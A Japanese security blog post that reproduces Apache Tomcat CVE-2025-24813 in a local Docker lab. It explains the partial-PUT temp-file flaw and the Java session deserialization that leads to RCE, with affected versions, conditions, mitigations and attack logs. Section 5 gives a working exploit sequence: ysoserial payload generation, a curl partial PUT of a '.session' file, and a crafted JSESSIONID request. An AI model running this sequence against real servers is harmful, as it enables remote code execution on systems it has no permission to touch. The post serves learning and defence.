
# CVE-2025-24813 — Vulnerability of Tomcat & Deserialization RCE

2026 CLPWN Advent Calendar 7本目

> **この記事について**
> セキュリティの学習を目的に、公開・修正済みの脆弱性 CVE-2025-24813 を、手元の Docker 環境の中だけで再現した記録です。
> 攻撃に使ったペイロードは [ysoserial](https://github.com/frohoff/ysoserial) で作り、実行させるコマンドは `touch` のような害のないものに留めています。

## 1. 導入

今回扱うのは、[Apache Tomcat](https://tomcat.apache.org/) の脆弱性 CVE-2025-24813 です。Tomcat は Web アプリケーションにおけるアプリケーションサーバ (APサーバ) の実行基盤としてよく使われる Java で書かれたソフトウェアです。

この脆弱性は、URL からファイル名を作るときの素朴な変換が足場になり、そこに Java のデシリアライズという古い問題が重なって、リモートコード実行（RCE）までを実現可能な脆弱性です。

この記事では、CVE-2025-24813 を利用した RCE までを実演し、攻撃を受けたサーバのログの確認までを行います。

## 2. CVE-2025-24813

[CVE-2025-24813](https://www.cve.org/CVERecord?id=CVE-2025-24813) は 2025 年 3 月に公開され、同じ月のうちに修正されました。

Tomcat の DefaultServlet は、部分 PUT（`Content-Range` 付きの PUT）で送られたファイルを、いったん作業ディレクトリの一時ファイルに組み立てます。この一時ファイルの名前を URL パスから作っていたため、攻撃者が名前を選んだファイルを作業ディレクトリに置けました。

このファイルが、セッションの保存ファイルと見なされて読み込まれると RCE に繋がります。アップロード中の機密ファイルの一時ファイルと名前が衝突すれば、その中身を読んだり書き換えたりもできました。

- 公開 2025-03-10（報告 2025-01-13）
- Apache の深刻度は Important。CVSS は NVD が 9.8
- 修正は 9.0.99・10.1.35・11.0.3

影響する版と修正版は次のとおりです。

| 系列 | 影響を受ける版 | 修正版 |
|---|---|---|
| 11.0 | 11.0.0-M1〜11.0.2 | 11.0.3 |
| 10.1 | 10.1.0-M1〜10.1.34 | 10.1.35 |
| 9.0 | 9.0.0.M1〜9.0.98 | 9.0.99 |
| 8.5 | 8.5.0〜8.5.100 | 2024-03-31 にサポート終了 |

## 3. 部分 PUT リクエストで作成される一時ファイル

### 前提となる条件

部分 PUT（partial PUT）は、ファイル全体ではなく、一部の範囲だけを PUT で送る使い方です。書き換える位置は `Content-Range` ヘッダで指定します。

```http
PUT /files/report.txt HTTP/1.1
Content-Range: bytes 100-199/1000
Content-Length: 100

contents ... 
```

Tomcat の DefaultServlet は、`allowPartialPut`（default on）が効いていれば、これを部分 PUT として扱います。ただし PUT そのものは、Tomcat の設定として、`readonly` を `false` にして書き込みを許したときだけ受け付けます。

### 脆弱性

DefaultServlet は、受け取った範囲で本来のファイルを直接書き換えません。9.0.98 の `executePartialPut()` は、一時ファイルを用意し、既存の中身を写してから、指定位置に受け取ったバイトを上書きし、最後にその一時ファイルで本来のファイルを置き換えます。

問題は、一時ファイルの作り方にありました。

- 置き場所（`ServletContext.TEMPDIR`。既定で `work/Catalina/<host>/<app>/`）
- ファイル名は URL パスの `/` を `.` に置き換えたもの（`/a/b.txt` なら `.a.b.txt`）
- 同じ名前のファイルが既にあれば、作り直さずにそのまま使う
- Tomcat が終わるまで消さない（`deleteOnExit()`）

このため、次の 2 つが起きます。

- 名前を任意に決められる: リクエストする URL が、そのままファイル名になる
- 違うパスが同じ名前になる: `/a/b.txt` と `/a.b.txt` はどちらも `.a.b.txt` になる ([CWE-44 パス等価](https://cwe.mitre.org/data/definitions/44.html))

これらの特性を使って Tomcat の作業ディレクトリに任意の名前のファイルを置くことができます。

## 4. Deserialization による任意コードの実行

Java には、メモリ上のオブジェクトをバイト列に変換（シリアライズ）、バイト列からオブジェクトを復元する デシリアライズ の仕組みがあります。Web アプリケーションにおいては、セッションのように、プログラムの状態をそのまま保存したいときに使われます。

危ないのは、復元が単なる値の詰め直しでは済まないことです。クラスによっては、デシリアライズの途中で特定のメソッド（`readObject` など）が自動的に呼ばれます。そのため、攻撃者が中身を決めたバイト列をデシリアライズさせると、攻撃者が選んだクラスの処理を、攻撃者が選んだ順番で動かせてしまいます。

攻撃者は、この「復元時に動く処理」を、クラスパスにあるライブラリの中から都合よくつなぎ合わせます。単体では無害なメソッドを数珠つなぎにして、最後にコマンド実行まで届かせる一連のつながりを**ガジェットチェーン**と呼びます。既存のコード断片（ガジェット）をつないで目的を果たす ROP と、同じ発想です。

この手法は、2015 年の AppSecCali での発表 [Marshalling Pickles](https://frohoff.github.io/appseccali-marshalling-pickles/) と [FoxGlove Security の記事](https://foxglovesecurity.com/2015/11/06/what-do-weblogic-websphere-jboss-jenkins-opennms-and-your-application-have-in-common-this-vulnerability/)、そしてガジェットチェーンを生成するツール ysoserial で広く知られるようになりました。この記事でもペイロード作成に ysoserial を使います。

## 5. PoC

部分 PUT を使えば作業ディレクトリに任意名のファイルを置けることを確認しました。先に言った デシリアライズ を使って RCE を行います。ここでは、Tomcat のセッション保存の仕組みを使って、配置されたファイルを デシリアライズ させます。

Tomcat は `PersistentManager` と `FileStore` を使って、セッションをファイルに保存します。保存先をサーバ側で指定しない場合、部分 PUT の一時ファイルと**同じ作業ディレクトリ**に `<セッションID>.session` という名前で保存し、読み込むときは Java のデシリアライズで復元します。置き場所も名前の決め方も部分 PUT の一時ファイルと一致します。

一連の流れはこうなります。

1. デシリアライズ中に任意の処理を起こすデータ（ペイロード）を用意する
2. ペイロードを、名前が `.session` で終わる URL へ部分 PUT で送る。作業ディレクトリに `<name>.session` が残る
3. `Cookie: JSESSIONID=<name>` を付けてアクセスする
4. Tomcat はそのファイルを保存済みのセッションと見なしてデシリアライズし、ガジェットが動く

再現には [vulhub](https://github.com/vulhub/vulhub) の `tomcat/CVE-2025-24813` を使います。

```sh
cd tomcat/CVE-2025-24813
docker compose up -d
```

### 段階 1: URLDNS で動作確認

いきなりコードを実行させる前に、「置いたファイルが本当にデシリアライズされるのか」だけを切り分けます。これには ysoserial の **URLDNS** を使います。URLDNS はデシリアライズされると、仕込んだホスト名の DNS 解決だけを起こすガジェットで、コードは実行しません。名前解決の問い合わせが出れば、経路が想定通りに動作したことになります。

```sh
java -jar ysoserial.jar URLDNS "http://urldns-01.cve24813.test" > payload.bin
```

これを `.session` で終わる URL へ部分 PUT し、対応する `JSESSIONID` でアクセスします。URL `/gopan.session` は一時ファイル `.gopan.session` になり、`JSESSIONID=.gopan` は FileStore に `.gopan.session` を読ませます。

```sh
SIZE=$(wc -c < payload.bin)
curl -T payload.bin \
  -H "Content-Range: bytes 0-$((SIZE-1))/$SIZE" \
  http://localhost:8080/gopan.session
curl -H "Cookie: JSESSIONID=.gopan" http://localhost:8080/
```

リクエストを送る前に、別の端末で DNS の問い合わせを捕まえておきます。

```sh
sudo tcpdump -ni any 'udp port 53'
```

`JSESSIONID` の GET を送った直後に、仕込んだホスト名への `A?` 問い合わせが出れば、部分 PUT で置いた `.session` が FileStore でデシリアライズされ、URLDNS が動作したことを確認できます。

```
03:47:46 eth0 Out ... A?    urldns-01.cve24813.test. (41)
03:47:46 eth0 In  ... NXDomain
```

応答は解決せず `NXDomain` ですが、問い合わせが出たことが確認できました。

### 段階 2: 害のないコマンドで RCE 

経路が通ったら、ガジェットを URLDNS から、コマンドを実行できるものに差し替えます。害の無いコマンドに留めます。

```sh
java -jar ysoserial.jar CommonsCollections5 "touch /tmp/touched" > payload.bin
```

```sh
docker compose exec tomcat ls -l /tmp/touched
```

ここで使ったペイロードは ysoserial が作ったもので、こちらで書いたコードは送っていません。コマンドも `touch` だけです。

> 正直やらなくてもいいかなと思いましたが、なんとなくやっておきます。

## 6. 脆弱性が成立する条件

CVSS は NVD が 9.8、CISA は 10.0 を付けました。ただしこれは、条件がそろった Tomcat を前提にした値です。RCE が成り立つには、次の**すべて**がそろう必要があります。

- DefaultServlet の書き込みが有効（`readonly=false` 既定で無効）
- 部分 PUT が有効（`allowPartialPut=true`。既定で有効）
- `FileStore` によるセッション保存を、既定の保存先で使っている（上記のPoCの場合）

最初の 2 つは DefaultServlet の `init-param`、3 つ目は `context.xml` の設定です。静的ファイルを返す DefaultServlet で PUT の書き込みを許し、かつ FileStore を既定の保存先で使う構成は、一般的な Web サーバではあまり見ない気がします。

実際、Rapid7 が GitHub で探しても、書き込みを許した設定は[約 200 件しか見つからなかった](https://www.rapid7.com/blog/post/2025/03/19/etr-apache-tomcat-cve-2025-24813-what-you-need-to-know/)と報告しています。

数字と実際のずれも、この条件の厳しさから来ています。Apache は CVSS を付けていません。Tomcat の Mark Thomas は「同じ脆弱性でも、利用者によって 0 にも 10 にもなる。条件を示すので各自で判断してほしい」と述べています。GreyNoise は公開 PoC をそのまま使った攻撃の試みを観測しましたが、Rapid7 は本番環境で成功した例を確認できなかったとしています。

更新できないときは、入口を閉じれば塞げます。`readonly` を既定の `true` に戻すか、PUT が要るなら `allowPartialPut` を `false` にします。

## 7. 攻撃時のログ

Tomcat 側のログを見てみましょう。アクセスログはペイロードを配置したときのPUT、その後のGETリクエストでデシリアライズを発火したときのログがありますね。エラーログにはセッションファイルをデシリアライズしたときの `ClassCastException` が出ています。

Access log

```log
 [06/Dec/2026:07:19:19 +0000] "PUT //gopan.session HTTP/1.1" 204 -
 [06/Dec/2026:07:19:19 +0000] "GET // HTTP/1.1" 500 2677
```

Error log

```log
06-Dec-2026 07:19:19.775 SEVERE [http-nio-8080-exec-7] org.apache.catalina.core.StandardHostValve.invoke Exception Processing [//]
        java.lang.ClassCastException: java.util.HashMap cannot be cast to java.lang.Long
                at org.apache.catalina.session.StandardSession.doReadObject(StandardSession.java:1199)
                at org.apache.catalina.session.StandardSession.readObjectData(StandardSession.java:846)
                at org.apache.catalina.session.FileStore.load(FileStore.java:203)
                at org.apache.catalina.session.PersistentManagerBase.loadSessionFromStore(PersistentManagerBase.java:723)
                at org.apache.catalina.session.PersistentManagerBase.swapIn(PersistentManagerBase.java:672)
                at org.apache.catalina.session.PersistentManagerBase.findSession(PersistentManagerBase.java:467)
                at org.apache.catalina.connector.Request.doGetSession(Request.java:2722)
                at org.apache.catalina.connector.Request.getSessionInternal(Request.java:2467)
                ...
```


## 8. まとめ

ひとつずつ見れば、どれも小さな取り決めです。URL の `/` を `.` に換えてファイル名にする。一時ファイルを消さずに残す。セッションを同じ場所に同じ形式のファイル名で保存する。デシリアライズでオブジェクトを復元する。それぞれは、普通の用途のために書かれたコードです。

今回扱った脆弱性は、名前を選べて残り続けるファイルを作れるところから始まり、別の仕組みがそのファイルをセッションとして読み込む。そこにデシリアライズの問題が重なって、RCE までつながるものでした。

脆弱性として面白いものではない というのが正直な感想ですが、素朴にJava Deserialization を使ったRCEを試すには、分かりやすく良い題材だったと思います。

## 参考

- CVE 記録: <https://www.cve.org/CVERecord?id=CVE-2025-24813>
- NVD: <https://nvd.nist.gov/vuln/detail/CVE-2025-24813>
- Rapid7 の分析: <https://www.rapid7.com/blog/post/2025/03/19/etr-apache-tomcat-cve-2025-24813-what-you-need-to-know/>
- Marshalling Pickles（AppSecCali 2015）: <https://frohoff.github.io/appseccali-marshalling-pickles/>
- ysoserial: <https://github.com/frohoff/ysoserial>
- vulhub java-chains: <https://github.com/vulhub/java-chains>
